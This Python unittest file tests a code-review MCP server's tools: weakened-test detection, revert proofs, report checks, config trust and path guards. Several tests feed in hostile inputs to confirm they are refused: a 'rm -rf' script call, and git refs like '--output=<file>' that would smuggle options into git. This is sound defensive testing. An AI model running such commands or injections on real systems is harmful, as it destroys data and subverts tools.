"""Tests for the MCP server: the tools against fixture repositories, the two servers' tool lists, and both HTTP endpoints
served by uvicorn. Run: `python -m unittest tests/test_mcp_server.py` with the project's dependencies installed."""
import ast
import asyncio
import json
import os
import re
import shutil
import socket
import sys
import subprocess
import tempfile
import threading
import time
import unittest
from concurrent.futures import ThreadPoolExecutor
from unittest import mock
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from mcp import Client  # noqa: E402

from proofmark_mcp import ask  # noqa: E402
from proofmark_mcp import config as rc  # noqa: E402
from proofmark_mcp import delegate as d  # noqa: E402
from proofmark_mcp import tools as t  # noqa: E402
from proofmark_mcp.server import (DEFAULT_PORT, DEV_PATH, MAIN_INSTRUCTIONS, MAIN_PATH, build_app,  # noqa: E402
                                build_dev_server, build_main_server, transcripts_globs)

DEV_ONLY = {"fixture_repo", "run_script", "plugin_check", "metrics_log", "server_info"}
WORKFLOW = {"project_config", "review_package", "check_weakened", "select_tests", "revert_proof", "test_first",
            "check_coverage", "self_check",
            "metrics_escaped", "metrics_report",
            "delegate_start", "delegate_status", "delegate_cancel", "models", "github_issues"}

# Answers the ten classes a project without ui.paths enables (no A11Y or DESIGN).
GOOD_REPORT = """STATUS: done
HEAD: {head}   COMMITS: Collapse inner spaces when normalising names
RAN: python tests/test_app.py exit=0: pass ("fails before" shown on BASE)
REVERT PROOF: test_inner_spaces red with app.py reverted, green restored; tree clean
SELF-CHECK: ACC N/A (no route) ENC N/A (no column) IN N/A (no input path) OUT N/A (no output) NET N/A (none)
  CFG N/A (no settings) FAIL CLEAR src/app.py:13 DATA N/A (no delete)
  DOC N/A (no docs) TEST CLEAR tests/test_app.py:14
DEVIATIONS: none
NOTICED, NOT FIXED: none
NEEDS: nothing
"""

# Apart from the WORKFLOW literal, so another lane's edit to that literal merges without a conflict.
WORKFLOW |= {"verify"}  # the gates in one call
WORKFLOW |= {"trust_project"}  # the person trusts a project's file in the client's dialog
WORKFLOW |= {"approve_settings"}  # and approves one exact change to it
WORKFLOW |= {"revert_proofs"}  # several revert proofs at once
WORKFLOW |= {"ci_status"}  # failed scheduled CI runs on the default branch


_TRUST_DIR = None
_OLD_TRUST_FILE = None
_RECEIPTS_DIR = None
_OLD_RECEIPTS_DIR = None


_MACHINE: dict = {}


def setUpModule():
    """Every test here uses its own trust store and receipts dir, never the user's."""
    global _TRUST_DIR, _OLD_TRUST_FILE, _RECEIPTS_DIR, _OLD_RECEIPTS_DIR
    _TRUST_DIR = tempfile.mkdtemp(prefix="proofmark-trust-")
    _OLD_TRUST_FILE = os.environ.get(rc.TRUST_FILE_ENV)
    os.environ[rc.TRUST_FILE_ENV] = os.path.join(_TRUST_DIR, "trusted.json")
    _RECEIPTS_DIR = tempfile.mkdtemp(prefix="proofmark-receipts-")
    _OLD_RECEIPTS_DIR = os.environ.get(t.RECEIPTS_DIR_ENV)
    os.environ[t.RECEIPTS_DIR_ENV] = _RECEIPTS_DIR
    # This machine's own settings change what the tools build; a test that wants one sets it itself.
    for k in (t.TEST_PYTHON_ENV, d.SKIP_PERMISSIONS_ENV):
        _MACHINE[k] = os.environ.pop(k, None)


def tearDownModule():
    for k, v in _MACHINE.items():
        if v is not None:
            os.environ[k] = v
    if _OLD_TRUST_FILE is None:
        os.environ.pop(rc.TRUST_FILE_ENV, None)
    else:
        os.environ[rc.TRUST_FILE_ENV] = _OLD_TRUST_FILE
    if _OLD_RECEIPTS_DIR is None:
        os.environ.pop(t.RECEIPTS_DIR_ENV, None)
    else:
        os.environ[t.RECEIPTS_DIR_ENV] = _OLD_RECEIPTS_DIR
    shutil.rmtree(_TRUST_DIR, ignore_errors=True)
    shutil.rmtree(_RECEIPTS_DIR, ignore_errors=True)


def configured(test: unittest.TestCase, scenario: str, toml: str | None, trusted: bool = True) -> dict:
    """A fresh fixture repository whose .proofmark.toml is replaced by `toml` (None: removed), deleted after the test.
    The file is trusted unless `trusted` is False."""
    f = t.fixture_repo(scenario)
    test.addCleanup(shutil.rmtree, f["path"], True)
    p = Path(f["path"]) / ".proofmark.toml"
    if toml is None:
        p.unlink()
    else:
        p.write_text(toml, encoding="utf-8", newline="\n")
        if trusted:
            rc.trust(f["path"])
    return f


def run(coro):
    return asyncio.run(coro)


class Fixtures(unittest.TestCase):
    """One fixture repository per scenario, shared by the tests below."""
    fx = {}

    @classmethod
    def setUpClass(cls):
        for scenario in ("fix", "weakened", "unproved", "clean"):
            cls.fx[scenario] = t.fixture_repo(scenario)
            rc.trust(cls.fx[scenario]["path"])
        cls.logdir = tempfile.mkdtemp(prefix="metrics-log-")
        os.environ["PROOFMARK_METRICS_LOG"] = os.path.join(cls.logdir, "log.jsonl")

    @classmethod
    def tearDownClass(cls):
        for f in cls.fx.values():
            shutil.rmtree(f["path"], ignore_errors=True)
        shutil.rmtree(cls.logdir, ignore_errors=True)
        os.environ.pop("PROOFMARK_METRICS_LOG", None)

    def args(self, scenario):
        f = self.fx[scenario]
        return dict(base=f["base"], head=f["head"], repo=f["path"])


class ToolTests(Fixtures):
    def test_check_weakened_is_clean_on_a_fix(self):
        r = t.check_weakened(**self.args("fix"))
        self.assertTrue(r["clean"], r["output"])
        self.assertEqual(r["unexcused"], [])

    def test_check_weakened_lists_skip_and_or_true(self):
        r = t.check_weakened(**self.args("weakened"))
        self.assertFalse(r["clean"])
        self.assertTrue(any("unittest.skip" in h for h in r["unexcused"]), r["unexcused"])
        self.assertTrue(any("|| true" in h for h in r["unexcused"]), r["unexcused"])
        self.assertIn("need a reason", r["verdict"])

    def test_check_weakened_rejects_unknown_ref(self):
        with self.assertRaises(t.ToolError):
            t.check_weakened(base="nope", head="HEAD", repo=self.fx["fix"]["path"])

    def test_select_tests_maps_source_to_test(self):
        r = t.select_tests(**self.args("fix"))
        self.assertEqual(r["tests"], ["tests/test_app.py"])
        self.assertIn("src/app.py changed", r["reasons"]["tests/test_app.py"])  # the default tests.map
        self.assertIn("changed test file", r["reasons"]["tests/test_app.py"])
        self.assertEqual(r["unmapped"], [])
        self.assertEqual(r["command"], "python tests/test_app.py")  # the fixture's tests.run_one
        self.assertNotIn("config", r)  # the fixture has a .proofmark.toml
        self.assertNotIn("long_check", r)

    def test_select_tests_docs_only(self):
        r = t.select_tests(**self.args("clean"))
        self.assertEqual(r["tests"], [])
        self.assertIsNone(r["command"])
        self.assertEqual(r["unmapped"], ["docs/usage.md"])

    def test_revert_proof_proves_a_fix(self):
        f = self.fx["fix"]
        r = t.revert_proof(test_command=f["test_command"], **self.args("fix"))
        self.assertTrue(r["proved"], r)
        self.assertEqual(r["reverted"]["exit"], 1)
        self.assertEqual(r["restored"]["exit"], 0)
        self.assertTrue(r["line"].startswith("REVERT PROOF:"))
        self.assertEqual(t.git(Path(f["path"]), "status", "--porcelain"), "")
        self.assertEqual(t.git(Path(f["path"]), "worktree", "list").count("\n"), 1)

    def test_revert_proof_catches_a_test_that_does_not_bite(self):
        f = self.fx["unproved"]
        r = t.revert_proof(test_command=f["test_command"], **self.args("unproved"))
        self.assertFalse(r["proved"])
        self.assertTrue(any("doesn't bite" in p for p in r["problems"]), r["problems"])

    def test_revert_proof_finds_a_missing_module_before_the_shown_tail(self):
        # The output shown is its last 1500 characters; the missing module is searched for in all of it.
        noisy = ("echo \"ModuleNotFoundError: No module named 'nopemod'\"; i=0; "
                 "while [ $i -lt 400 ]; do echo ..........; i=$((i+1)); done; exit 1")
        r = t.revert_proof(test_command=noisy, **self.args("fix"))
        self.assertNotIn("nopemod", r["restored"]["output"])
        self.assertNotIn("whole", r["restored"])
        self.assertTrue(any("No module named nopemod" in p for p in r["problems"]), r["problems"])

    def test_revert_proof_needs_a_code_change(self):
        f = self.fx["fix"]
        with self.assertRaises(t.ToolError):
            t.revert_proof(base=f["head"], head=f["head"], repo=f["path"], test_command="true")
        with self.assertRaises(t.ToolError):
            t.revert_proof(test_command="  ", **self.args("fix"))

    def test_self_check_template_has_a_line_per_default_class(self):
        r = t.self_check(**self.args("fix"))
        lines = r["template"].splitlines()
        self.assertEqual([ln.split(":")[0] for ln in lines], list(rc.DEFAULT_CLASSES))  # no ui.paths: no A11Y, DESIGN
        self.assertEqual(r["classes"], list(rc.DEFAULT_CLASSES))
        self.assertIn("FAIL", r["applies"])
        self.assertIn("TEST", r["applies"])
        self.assertNotIn("A11Y", list(r["applies"]) + r["not_applicable"])
        clean = t.self_check(**self.args("clean"))
        self.assertIn("DOC", clean["applies"])
        self.assertIn("TEST", clean["not_applicable"])

    def test_review_package_writes_a_file_with_commits(self):
        r = t.review_package(**self.args("fix"))
        self.addCleanup(lambda: os.path.exists(r["path"]) and os.remove(r["path"]))
        self.assertTrue(os.path.exists(r["path"]), r["path"])
        self.assertEqual(len(r["commits"]), 1)
        self.assertIn("Collapse inner spaces", r["commits"][0])
        text = Path(r["path"]).read_text(encoding="utf-8")
        self.assertIn("## Diff", text)
        self.assertEqual(r["risks"], [])
        weak = t.review_package(**self.args("weakened"))
        self.addCleanup(lambda: os.path.exists(weak["path"]) and os.remove(weak["path"]))
        self.assertEqual([x["risk"] for x in weak["risks"]], ["ci"])  # the default review.risks

    def test_review_package_refuses_an_empty_range(self):
        f = self.fx["fix"]
        with self.assertRaises(t.ToolError):
            t.review_package(base=f["head"], head=f["head"], repo=f["path"])

    def test_verify_report_accepts_a_good_report(self):
        f = self.fx["fix"]
        r = t.verify_report(base=f["base"], report=GOOD_REPORT.format(head=f["head"][:12]), repo=f["path"])
        self.assertEqual(r["problems"], [])
        self.assertTrue(r["ok"])
        self.assertEqual(r["head"], f["head"])
        self.assertTrue(r["check_weakened"]["clean"])

    def test_verify_report_names_what_is_wrong(self):
        f = self.fx["weakened"]
        bad = GOOD_REPORT.format(head=f["head"][:12]).replace("STATUS: done", "STATUS: finished") \
            .replace("Collapse inner spaces when normalising names", "Something else") \
            .replace("FAIL CLEAR src/app.py:13", "FAIL should be fine").replace("  DOC N/A (no docs)", "")
        r = t.verify_report(base=f["base"], report=bad, repo=f["path"])
        self.assertFalse(r["ok"])
        joined = "\n".join(r["problems"])
        self.assertIn("STATUS must be", joined)
        self.assertIn("commit not in the report", joined)
        self.assertIn("hedge", joined)
        self.assertIn("doesn't answer: DOC", joined)
        self.assertIn("check-weakened", joined)
        missing = t.verify_report(base=f["base"], report="STATUS: done\nnothing else", repo=f["path"])
        self.assertIn("no HEAD: line", missing["problems"])

    def test_a_fixers_report_answers_only_the_classes_its_fixes_touch(self):
        f = self.fx["fix"]
        report = GOOD_REPORT.format(head=f["head"][:12])
        partial = report.replace(report.split("SELF-CHECK:")[1].split("DEVIATIONS:")[0],
                                 " FAIL FIXED; TEST CLEAR tests/test_app.py:14\n")
        self.assertIn("SELF-CHECK doesn't answer: ACC", "\n".join(
            t.verify_report(f["base"], partial, repo=f["path"])["problems"]))  # an implementer answers every class
        r = t.verify_report(f["base"], partial, repo=f["path"], role="fixer")
        self.assertEqual(r["problems"], [])
        self.assertTrue(r["ok"])
        none = report.replace(report.split("SELF-CHECK:")[1].split("DEVIATIONS:")[0], " nothing touched\n")
        self.assertIn("SELF-CHECK answers no class", "\n".join(
            t.verify_report(f["base"], none, repo=f["path"], role="fixer")["problems"]))
        with self.assertRaises(t.ToolError):
            t.verify_report(f["base"], partial, repo=f["path"], role="reviewer")

    def test_the_instructions_name_every_tool_and_never_say_poll(self):
        self.assertNotIn("poll delegate_status", MAIN_INSTRUCTIONS)
        for name in WORKFLOW:
            self.assertRegex(MAIN_INSTRUCTIONS, rf"\b{name}\b")
        self.assertIn("proofmark:gates", MAIN_INSTRUCTIONS)
        # MCP test round u9: the instructions are the routing; what each tool writes is in its own description (b10).
        self.assertIn("Only delegate_start and check_coverage with update=True change the repository",
                      " ".join(MAIN_INSTRUCTIONS.split()))
        self.assertIn("in the system temp folder", " ".join(t.review_package.__doc__.split()))
        self.assertLessEqual(len(MAIN_INSTRUCTIONS), 900)
        # MCP test round u8: delegate_start's description said "poll"; the instructions and the skill say never poll.
        self.assertNotIn("poll", d.delegate_start.__doc__)
        self.assertIn("read delegate_status once you need the result", " ".join(d.delegate_start.__doc__.split()))

    def in_repo(self, scenario="fix"):
        """PROOFMARK_REPO names a fixture for the rest of the test: metrics records need a project."""
        env = mock.patch.dict(os.environ, {"PROOFMARK_REPO": self.fx[scenario]["path"]})
        env.start()
        self.addCleanup(env.stop)

    def test_metrics_without_a_repository_never_guess_the_project(self):
        log = os.path.join(tempfile.mkdtemp(prefix="metrics-norepo-"), "log.jsonl")
        self.addCleanup(shutil.rmtree, os.path.dirname(log), True)
        with mock.patch.dict(os.environ, {"PROOFMARK_METRICS_LOG": log}):
            old = os.environ.pop("PROOFMARK_REPO", None)
            try:
                with self.assertRaises(t.ToolError) as cm:
                    t.metrics_escaped(change="42", found_by="user")
                self.assertIn("no repository", str(cm.exception))
                with self.assertRaises(t.ToolError):
                    t.run_script("metrics", ["round", "--change", "42", "--round", "1"])
                self.assertFalse(os.path.exists(log))  # nothing filed under the plugin folder's name
                r = t.metrics_report(split="2000-01-01")
                self.assertIn("every project", r["scope"])
            finally:
                if old:
                    os.environ["PROOFMARK_REPO"] = old

    def test_metrics_report_json(self):
        r = t.metrics_report(split="2026-01-15")
        self.assertEqual(r["split"], "2026-01-15")
        self.assertIn("agents", r)
        f = configured(self, "clean", '[metrics]\nadopted = "2026-02-01"\n')
        self.assertEqual(t.metrics_report(repo=f["path"])["split"], "2026-02-01")  # metrics.adopted is the default

    def test_crlf_files_are_found(self):
        import subprocess as sp
        d = Path(tempfile.mkdtemp(prefix="crlf-"))
        self.addCleanup(shutil.rmtree, d, True)
        sp.run(["git", "init", "-q", str(d)], check=True)
        sp.run(["git", "-C", str(d), "config", "core.autocrlf", "false"], check=True)
        (d / "ok.txt").write_bytes(b"a\nb\n")
        (d / "bad.txt").write_bytes(b"a\r\nb\r\n")
        sp.run(["git", "-C", str(d), "add", "-A"], check=True)
        self.assertEqual(t.crlf_files(d), ["bad.txt"])
        self.assertEqual(t.crlf_files(d / "not-a-repo"), [])

    def test_heading_slugs_follow_github(self):
        md = "# Top\n## How it fits together\n### `review_package` (§6)\n## Outcomes, and how they're measured\n" \
             "## FAQ\n## FAQ\n```\n## Not a heading\n```\n## [Linked](x.md) *heading*\n"
        self.assertEqual(t.heading_slugs(md), {"top", "how-it-fits-together", "review_package-6",
                                               "outcomes-and-how-theyre-measured", "faq", "faq-1", "linked-heading"})

    def test_broken_anchors_are_found(self):
        d = Path(tempfile.mkdtemp(prefix="anchors-"))
        self.addCleanup(shutil.rmtree, d, True)
        (d / "other.md").write_text("# Other\n## Setup in detail\n", encoding="utf-8")
        md = d / "README.md"
        text = ("# Readme\n## Getting started\nSee [a](#getting-started), [b](#gone), [c](other.md#setup-in-detail),\n"
                "[d](other.md#missing), [e](https://x.example/#y), [f](script.py#L3).\n```\n[g](#in-a-fence)\n```\n")
        md.write_text(text, encoding="utf-8")
        with mock.patch.object(t, "PLUGIN_ROOT", d):
            found = t.broken_anchors(md, text)
        self.assertEqual(found, ["README.md links to a heading that isn't there: #gone",
                                 "README.md links to a heading that isn't there: other.md#missing"])

    def test_a_version_to_bump_is_a_release_note_until_release(self):
        # CONTRIBUTING: the version is bumped at release, so on a branch it is a note, not a problem.
        note = "origin/main already has version 9.9.9 ..."
        with mock.patch.object(t, "version_against_origin", return_value=note):
            r = t.plugin_check(validate=False)
            self.assertNotIn(note, r["problems"])
            self.assertEqual(r["release"], note)
            r = t.plugin_check(validate=False, release=True)
            self.assertIn(note, r["problems"])
            self.assertFalse(r["ok"])

    def test_frontmatter_that_strict_yaml_rejects_is_found(self):
        # Claude Code read the gates skill's unquoted description with ": " in it; Codex, OpenCode, pi and OpenClaw
        # drop such a skill (NVIDIA SkillEvaluator harness-check, 2026-12-13).
        bad = {"description: Use when: a thing happens": "': '",
               "description: run it # then stop": "' #'",
               "description: `code` first": "start with",
               "description: \"unclosed": "quote",
               "description: 'it's here'": "quote"}
        for line, why in bad.items():
            with self.subTest(line=line):
                found = t.frontmatter_problems("name: x\n" + line)
                self.assertEqual(len(found), 1, found)
                self.assertIn(why, found[0])
        for fm in ("name: x\ndescription: plain words, commas and C# are fine",
                   'name: x\ndescription: "a: b, and an escaped \\" quote"',
                   "name: x\ndescription: 'it''s: fine'",
                   "name: x\ndescription: >-\n  folded: text # kept\n  more",
                   "name: x\ntools: Bash, Read, Edit\nmodel: sonnet",
                   "name: x\nurl: https://example.com/a#b"):
            with self.subTest(fm=fm):
                self.assertEqual(t.frontmatter_problems(fm), [])

    def test_plugin_check_passes_here(self):
        r = t.plugin_check()
        self.assertEqual(r["problems"], [])
        self.assertTrue(r["ok"])
        if r["validate"]["ran"]:  # the real CLI: passed, and the only warning is the one we expect
            self.assertTrue(r["validate"]["passed"])
            self.assertEqual(r["validate"]["warnings"], [])
        else:
            self.assertIn("validate", r["next"])
            self.assertFalse(t.plugin_check(require_validate=True)["ok"])

    def test_parse_validate_reads_real_output(self):
        text = (Path(__file__).parent / "fixtures" / "plugin-validate-2.1.335.txt").read_text(encoding="utf-8")
        p = t.parse_validate(text)
        self.assertEqual(p["errors"], [])
        self.assertEqual(len(p["warnings"]), 1)
        self.assertIn("CLAUDE.md at the plugin root", p["warnings"][0])
        self.assertEqual(len(p["directory"]), 3)  # license (refused), icon and privacy URL (warnings)
        self.assertTrue(any("LICENSE_MISSING" in d for d in p["directory"]))
        self.assertFalse(any("skills:" in x for x in p["warnings"] + p["directory"]))  # "Provides:" isn't a finding
        legacy = text.replace("❯", ">")  # what a cp1252 console shows
        self.assertEqual(t.parse_validate(legacy), p)
        errs = t.parse_validate("✘ Found 2 errors:\n\n  ❯ a\n  ❯ b\n\nProvides:\n  ❯ skills: x\n")
        self.assertEqual(errs["errors"], ["a", "b"])

    def test_find_claude_cli_prefers_the_env_var(self):
        fake = Path(self.fx["fix"]["path"]) / "claude.exe"
        fake.write_text("", encoding="utf-8")
        old = os.environ.get("PROOFMARK_CLAUDE_CLI")
        try:
            os.environ["PROOFMARK_CLAUDE_CLI"] = str(fake)
            self.assertEqual(t.find_claude_cli(), (str(fake), "PROOFMARK_CLAUDE_CLI"))
            os.environ["PROOFMARK_CLAUDE_CLI"] = str(fake) + ".missing"
            cli, why = t.find_claude_cli()
            self.assertIsNone(cli)
            self.assertIn("isn't a file", why)
            r = t.plugin_check(require_validate=True)
            self.assertFalse(r["ok"])
            self.assertTrue(any("didn't run" in x for x in r["problems"]))
        finally:
            if old is None:
                os.environ.pop("PROOFMARK_CLAUDE_CLI", None)
            else:
                os.environ["PROOFMARK_CLAUDE_CLI"] = old
            fake.unlink()

    def test_bundled_cli_newest_version_wins(self):
        appdata = Path(tempfile.mkdtemp(prefix="appdata-"))
        self.addCleanup(shutil.rmtree, appdata, True)
        for v in ("2.1.9", "2.1.335", "2.1.40"):  # 2.1.335 is newest, though not last as text
            d = appdata / "Claude-Data" / "claude_x" / "claude-code" / v / "abc"
            d.mkdir(parents=True)
            (d / "claude.exe").write_text("", encoding="utf-8")
        saved = {k: os.environ.get(k) for k in ("PROOFMARK_CLAUDE_CLI", "LOCALAPPDATA", "PATH")}
        try:
            os.environ.pop("PROOFMARK_CLAUDE_CLI", None)
            os.environ["PATH"] = ""
            os.environ["LOCALAPPDATA"] = str(appdata)
            cli, why = t.find_claude_cli()
            self.assertIn(os.path.join("claude-code", "2.1.335"), cli)
            self.assertIn("bundled", why)
        finally:
            for k, v in saved.items():
                if v is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = v

    def test_run_script_refuses_unknown_name(self):
        with self.assertRaises(t.ToolError):
            t.run_script("rm", ["-rf"], self.fx["fix"]["path"])
        r = t.run_script("check-weakened", [self.fx["fix"]["base"]], self.fx["fix"]["path"])
        self.assertEqual(r["exit"], 0)

    def test_repo_is_required(self):
        old = os.environ.pop("PROOFMARK_REPO", None)
        try:
            with self.assertRaises(t.ToolError):
                t.resolve_repo(None)
        finally:
            if old:
                os.environ["PROOFMARK_REPO"] = old


    def test_a_ref_that_looks_like_an_option_is_refused(self):
        # A caller's ref reaches git; one starting with "-" would be an option (--output=<file> writes a file).
        f = self.fx["fix"]
        out = Path(f["path"]) / "written"
        calls = {
            "review_package": lambda base, head: t.review_package(base, head, repo=f["path"]),
            "check_weakened": lambda base, head: t.check_weakened(base, head, repo=f["path"]),
            "select_tests": lambda base, head: t.select_tests(base, head, repo=f["path"]),
            "revert_proof": lambda base, head: t.revert_proof(base, head, "true", repo=f["path"]),
            "test_first": lambda base, head: t.test_first(base, head, "true", repo=f["path"]),
            "self_check": lambda base, head: t.self_check(base, head, repo=f["path"]),
            "verify_report": lambda base, head: t.verify_report(base, GOOD_REPORT.format(head=head), repo=f["path"]),
        }
        for name, call in calls.items():
            for bad in (f"--output={out}", "-p", "--all", ""):
                for args in ((bad, f["head"]), (f["base"], bad)):
                    if name == "verify_report" and args[0] != bad:
                        continue  # its head comes from the report's sha
                    with self.subTest(tool=name, args=args):
                        with self.assertRaises(t.ToolError) as e:
                            call(*args)
                        self.assertIn("not a git ref", str(e.exception))
        # delegate_start refuses everything while delegation is off, so try it where the project turns it on.
        on = configured(self, "fix", "[delegate]\nenabled = true\n")
        for bad in (f"--output={out}", "-p"):
            with self.subTest(tool="delegate_start", base=bad):
                with self.assertRaises(t.ToolError) as e:
                    d.delegate_start("TASK: x", base=bad, branch="ref-guard-test", repo=on["path"])
                self.assertIn("not a git ref", str(e.exception))
            for script in ("check-weakened", "review-package"):
                for args in ([bad, f["head"]], [f["base"], bad]):
                    with self.subTest(script=script, args=args):
                        r = t.run_script(script, args, f["path"])
                        self.assertEqual(r["exit"], 2, r)
                        self.assertIn("not a git ref", r["stderr"])
        self.assertFalse(list(Path(f["path"]).glob("written*")))


class ConfigTests(unittest.TestCase):
    """A project's .proofmark.toml changes what the tools do, and each call reads its own repository's file."""

    def test_project_config_reports_the_file_and_its_problems(self):
        f = configured(self, "fix", '[project]\nname = "shop"\n[tests]\nrun_on = "x"\n')
        s = t.project_config(f["path"])
        self.assertEqual(s["source"], str(Path(f["path"]) / ".proofmark.toml"))
        self.assertEqual(s["values"]["project"]["name"], "shop")
        self.assertTrue(any("tests.run_on" in p for p in s["problems"]), s["problems"])
        r = t.select_tests(**{k: f[k] for k in ("base", "head")}, repo=f["path"])
        self.assertTrue(any("tests.run_on" in p for p in r["config_problems"]), r)
        self.assertEqual(r["tests"], ["tests/test_app.py"])  # the bad key is reported; the rest still works

    def test_project_config_says_when_delegation_is_on_but_antigravity_cant_take_tasks(self):
        # Sanguity, 0.12.0: delegate.enabled was on, the machine setting was not, and every implementer task stayed
        # on Claude for three days with nothing said.
        f = configured(self, "fix", "[delegate]\nenabled = true\n")
        note = "PROOFMARK_AGY_SKIP_PERMISSIONS"
        with mock.patch.dict(os.environ, {"PROOFMARK_AGY_SKIP_PERMISSIONS": "", "PROOFMARK_OFF": ""}):
            self.assertTrue(any(note in n for n in t.project_config(f["path"])["notes"]))
        with mock.patch.dict(os.environ, {"PROOFMARK_AGY_SKIP_PERMISSIONS": "1"}):
            self.assertFalse(any(note in n for n in t.project_config(f["path"])["notes"]))
        with mock.patch.dict(os.environ, {"PROOFMARK_AGY_SKIP_PERMISSIONS": "", "PROOFMARK_OFF": "agy_worker"}):
            self.assertFalse(any(note in n for n in t.project_config(f["path"])["notes"]))  # turned off on purpose
        off = configured(self, "fix", "")
        with mock.patch.dict(os.environ, {"PROOFMARK_AGY_SKIP_PERMISSIONS": ""}):
            self.assertFalse(any(note in n for n in t.project_config(off["path"])["notes"]))

    def test_project_config_says_when_tests_would_run_with_the_servers_own_python(self):
        # Sanguity: python3 on the server's PATH was its own venv's, without the app's packages, so every verify
        # failed on imports until the agent retyped each command.
        if sys.prefix == sys.base_prefix:
            self.skipTest("the test runner's Python isn't a virtual environment")
        # `python`: a virtual environment has it on every system (on Windows, no python3).
        f = configured(self, "fix", '[tests]\nrun_one = "python {files}"\nrun_all = "python -m unittest"\n')
        own = os.path.dirname(sys.executable)
        path = own + os.pathsep + os.environ.get("PATH", "")
        note = "PROOFMARK_TEST_PYTHON"
        with mock.patch.dict(os.environ, {"PATH": path, "PROOFMARK_TEST_PYTHON": ""}):
            self.assertTrue(any(note in n for n in t.project_config(f["path"])["notes"]))
        with mock.patch.dict(os.environ, {"PATH": path, "PROOFMARK_TEST_PYTHON": sys.executable}):
            self.assertFalse(any(note in n for n in t.project_config(f["path"])["notes"]))
        npm = configured(self, "fix", '[tests]\nrun_one = "npm test -- {files}"\nrun_all = "npm test"\n')
        with mock.patch.dict(os.environ, {"PATH": path, "PROOFMARK_TEST_PYTHON": ""}):
            self.assertFalse(any(note in n for n in t.project_config(npm["path"])["notes"]))

    def test_an_untrusted_file_withholds_its_commands(self):
        toml = ('[tests]\nrun_one = "python {files}"\n[long_check]\ncommand = "long-check"\n'
                "paths = '^src/'\n")
        f = configured(self, "fix", toml, trusted=False)
        args = {"base": f["base"], "head": f["head"], "repo": f["path"]}
        s = t.project_config(f["path"])
        self.assertFalse(s["trusted"])
        self.assertEqual(s["untrusted_commands"], {"tests.run_one": "python {files}",
                                                   "long_check.command": "long-check"})
        self.assertIn(" trust --repo ", s["trust_command"])
        r = t.select_tests(**args)
        self.assertEqual(r["tests"], ["tests/test_app.py"])  # still listed
        self.assertFalse(r["trusted"])
        self.assertIsNone(r["command"])
        self.assertEqual(r["commands"], [])
        self.assertIn(s["trust_command"], r["trust"])
        self.assertNotIn("long-check", json.dumps(r))  # long_check.command isn't handed out either
        # Trusting the file gives the commands; editing it takes them away again.
        rc.trust(f["path"])
        s = t.project_config(f["path"])
        self.assertTrue(s["trusted"])
        self.assertNotIn("untrusted_commands", s)
        r = t.select_tests(**args)
        self.assertEqual(r["command"], "python tests/test_app.py")
        self.assertNotIn("trust", r)
        p = Path(f["path"]) / ".proofmark.toml"
        p.write_text(toml.replace("long-check", "long-check --all"), encoding="utf-8", newline="\n")
        os.utime(p, ns=(time.time_ns() + 10**9,) * 2)
        self.assertIsNone(t.select_tests(**args)["command"])
        self.assertFalse(t.project_config(f["path"])["trusted"])
        # With no file at all there is nothing to trust: the defaults are proofmark's own.
        none = configured(self, "fix", None)
        self.assertTrue(t.project_config(none["path"])["trusted"])
        self.assertEqual(t.select_tests(none["base"], none["head"], repo=none["path"])["command"],
                         "python -m pytest tests/test_app.py")

    def test_review_package_out_is_kept_to_review_files_in_temp(self):
        f = configured(self, "fix", "")
        args = {"base": f["base"], "head": f["head"], "repo": f["path"]}
        inside_repo = Path(f["path"]) / "review-x.md"
        tmpdir = Path(tempfile.mkdtemp(prefix="review-out-"))
        self.addCleanup(shutil.rmtree, tmpdir, True)
        other = tmpdir / "notes.md"
        other.write_text("keep me\n", encoding="utf-8")
        for bad, why in ((str(inside_repo), "outside the repository"),
                         (str(tmpdir / "review-x.txt"), ".md file"),
                         (str(other), "isn't an earlier review file"),
                         (str(tmpdir), ".md file"),
                         (str(tmpdir / ".." / ".." / "escape-review.md"), "under the system temp folder")):
            with self.subTest(out=bad):
                with self.assertRaises(t.ToolError) as e:
                    t.review_package(out=bad, **args)
                self.assertIn(why, str(e.exception))
        self.assertEqual(other.read_text(encoding="utf-8"), "keep me\n")
        self.assertFalse(inside_repo.exists())
        with self.assertRaises(t.ToolError):
            t.run_script("review-package", [f["base"], f["head"], str(other)], f["path"])
        # A new review file in temp, and then the same one again, are fine.
        ok = tmpdir / "review-mine.md"
        for _ in range(2):
            r = t.review_package(out=str(ok), **args)
            self.assertTrue(ok.is_file(), r)

    def test_path_lists_read_as_git_reads_them(self):
        self.assertTrue(t._in_paths("app/x.py", ["app"]))
        self.assertTrue(t._in_paths("app/x.py", ["app/"]))
        self.assertTrue(t._in_paths("app/x.py", ["./app"]))
        self.assertTrue(t._in_paths("app", ["app"]))
        self.assertFalse(t._in_paths("apple/x.py", ["app"]))
        self.assertTrue(t._in_paths("docs/x.md", ["*.md"]))
        f = configured(self, "fix", '[code]\npaths = ["app"]\n[tests]\ndirs = ["spec"]\n')
        cfg = rc.load(f["path"])
        self.assertTrue(t._is_code(cfg, "app/x.py"))
        self.assertTrue(t._is_test(cfg, "spec/x_spec.rb"))
        # tests.files makes a test outside tests.dirs, so it isn't source code; .proofmark.toml is never code.
        f = configured(self, "fix", "[tests]\nfiles = '^test/.*\\.test\\.js$'\n")
        cfg = rc.load(f["path"])
        self.assertFalse(t._is_code(cfg, "test/a.test.js"))
        self.assertTrue(t._is_code(cfg, "src/a.js"))
        self.assertFalse(t._is_code(cfg, ".proofmark.toml"))

    def test_the_adopting_commit_is_settings_not_code(self):
        f = configured(self, "fix", None)
        repo = Path(f["path"])
        git = lambda *a: subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a],
                                        cwd=repo, check=True, capture_output=True)
        git("add", "-A")
        git("commit", "-q", "-m", "drop the file")
        (repo / ".proofmark.toml").write_text((Path(t.PLUGIN_ROOT) / "templates" / "proofmark.toml").read_text(
            encoding="utf-8"), encoding="utf-8", newline="\n")
        git("add", "-A")
        git("commit", "-q", "-m", "adopt proofmark")
        s = t.self_check(base="HEAD~1", head="HEAD", repo=f["path"])
        self.assertEqual(s["applies"], {}, s["applies"])
        self.assertEqual(t.select_tests(base="HEAD~1", head="HEAD", repo=f["path"])["unmapped"], [])
        cw = t.check_weakened(base="HEAD~1", head="HEAD", repo=f["path"])
        self.assertEqual([h.split(":")[0] for h in cw["unexcused"]], [".proofmark.toml changed"])  # adopting is the owner's

    def test_without_a_file_the_defaults_apply_and_the_result_says_so(self):
        f = configured(self, "fix", None)
        s = t.project_config(f["path"])
        self.assertIsNone(s["source"])
        self.assertEqual(s["notes"][0], rc.NO_FILE_NOTE)
